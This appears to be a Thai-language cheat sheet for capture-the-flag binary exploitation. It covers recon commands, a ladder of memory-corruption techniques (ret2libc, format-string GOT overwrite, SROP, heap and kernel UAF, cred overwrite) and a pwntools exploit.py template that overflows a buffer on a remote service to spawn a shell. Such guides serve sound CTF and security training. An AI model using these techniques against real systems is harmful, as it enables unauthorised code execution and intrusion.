# Binary Exploitation / Pwn

**When:** ได้ ELF/PE + netcat host:port + "ให้ shell มาหน่อย"

## Recon (ต้องได้ก่อนเขียน exploit)

```bash
checksec --file=./pwn        # หรือ rabin2 -I ./pwn
file ./pwn
python -c "from pwn import *; print(cyclic(200))"    # pattern
```

ต้องรู้ให้ครบ: arch, PIE, NX, canary, RELRO, seccomp, ขนาด buffer, input function (`gets`/`read(n)`).

## Ladder

1. ret2win (no PIE, มี `win()`/`system("/bin/sh")`) -> offset + `p64(win)`
2. ret2libc (NX on, PIE off) -> leak `puts@got` -> คำนวณ base -> `system`
3. format string (`%p` หา offset -> `%n` เขียน GOT)
4. SROP / sigreturn (seccomp อนุญาต `read/write/exit` เท่านั้น)
5. heap: tcache poisoning, UAF, double free
6. kernel module / `/dev/xxx`: UAF, PCP spray, cred overwrite
7. TOCTOU / multi-session: สอง connection แข่งกัน

## Rules

- offset ผิด = crash โดยคุม EIP ไม่ได้ -> อย่าเดา, ใช้ `cyclic_find`
- ถ้ามี canary -> ต้อง leak ก่อน (format string / `puts` overread)
- seccomp เปิด -> `ROPgadget --only 'syscall|ret'` + ดู allowed syscalls จาก `seccomp-tools`
- **Windows รัน ELF ไม่ได้** -> analyze header ด้วย Python, ยก dynamic ไป WSL/Docker
- chain หลาย stage (P1->P2->P3) -> เขียน script เดียว end-to-end ห้ามแยกแก้ทีละท่อน
- ทุก exploit > 1 บรรทัด -> `exploit.py` (มี `if __name__` + argparse target)

## exploit.py โครงมาตรฐาน

```python
from pwn import *
context.binary = elf = ELF('./pwn')
context.log_level = 'info'
io = remote(sys.argv[1], int(sys.argv[2]))   # หรือ process('./pwn')
OFFSET = cyclic_find(0x6161616c)
payload = flat({OFFSET: p64(elf.symbols['win'])})
io.sendline(payload)
io.interactive()
```

## Lessons

- `references/lessons/2026-stdio-quals.md` (TOCTOU multi-session, IP-pinned seccomp, kernel page-UAF, Windows chain)
